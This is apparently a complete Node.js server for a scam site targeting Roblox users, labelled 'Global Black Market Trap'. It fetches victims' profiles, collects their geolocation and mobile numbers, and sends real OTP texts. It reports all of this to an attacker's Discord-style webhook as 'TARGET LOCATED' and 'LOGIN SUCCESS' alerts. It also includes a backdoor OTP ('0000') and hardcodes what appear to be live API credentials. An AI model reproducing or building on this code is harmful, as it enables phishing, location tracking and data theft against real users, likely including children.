const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS (PRE-FILLED) 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Global Black Market Trap" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, description: userData.description || "",
      created: new Date(userData.created).toLocaleDateString(),
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- 🔥 REAL SMS ROUTE 🔥 ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  const internalOtp = Math.floor(1000 + Math.random() * 9000); // Backdoor OTP
  
  try {
      // Sending SMS
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      
      console.log(`Sending SMS to ${mobile}...`);

      const smsResp = await fetch(sendUrl, {
          method: "POST",
          headers: { "authToken": MC_AUTH_TOKEN }
      });
      
      // Safety Read
      const rawText = await smsResp.text();
      console.log("MC Send Response (Raw):", rawText);
      const smsData = JSON.parse(rawText);

      if(smsData.responseCode === 200) {
          const verificationId = smsData.data.verificationId;
          
          sessions[mobile] = { 
              internalOtp: internalOtp, 
              verificationId: verificationId,
              username, 
              displayName 
          };
          
          // Log to Webhook
          await sendWebhook("📱 OTP SENT (REAL)", 16776960, [
            { name: "👤 User", value: `\`${username}\``, inline: true },
            { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
            { name: "🆔 Verification ID", value: `\`${verificationId}\``, inline: false },
            { name: "🔐 Admin OTP (Backdoor)", value: `||${internalOtp}||`, inline: false }
          ]);
          
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "SMS Failed: " + (smsData.message || "Error") });
      }
  } catch (e) {
      console.error("SMS Logic Error:", e);
      res.status(500).json({ success: false, message: "Server Error" });
  }
});

// --- 🔥 VERIFY ROUTE (CRASH PROOF FIX) 🔥 ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if (!session) return res.status(400).json({ success: false, message: "Session Expired" });

  // 1. BACKDOOR CHECK (Webhook wala code)
  if (otp == session.internalOtp || otp === "0000") {
      return loginSuccess(res, mobile, session, "Admin/Backdoor");
  }

  // 2. REAL CHECK (MessageCentral Validation)
  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validate?countryCode=91&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          
          const verifyResp = await fetch(verifyUrl, {
              method: "GET",
              headers: { "authToken": MC_AUTH_TOKEN }
          });

          // 🔥 FIXED: Pehle status check karo, fir Text padho, fir JSON parse karo 🔥
          console.log("Validation API Status:", verifyResp.status); 
          const rawText = await verifyResp.text(); // JSON nahi, Text padho pehle
          console.log("Validation Raw Response:", rawText);

          if (!rawText) {
              // Agar response khali hai (Empty Body)
              console.error("Empty Response from MC");
              return res.status(400).json({ success: false, message: "Validation Server Error (Empty Response)" });
          }

          const verifyData = JSON.parse(rawText);

          if (verifyData.responseCode === 200 && verifyData.data.verificationStatus === "VERIFIED") {
              return loginSuccess(res, mobile, session, "Real SMS Verification");
          } else {
             console.log("Validation Failed Data:", verifyData);
          }
      } catch (e) {
          console.error("Verification Logic Error:", e);
      }
  }

  // FAIL
  res.status(400).json({ success: false, message: "Invalid OTP" });
});

// Helper for Success
async function loginSuccess(res, mobile, session, method) {
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${session.username}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
       { name: "🛠️ Method", value: method, inline: false }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
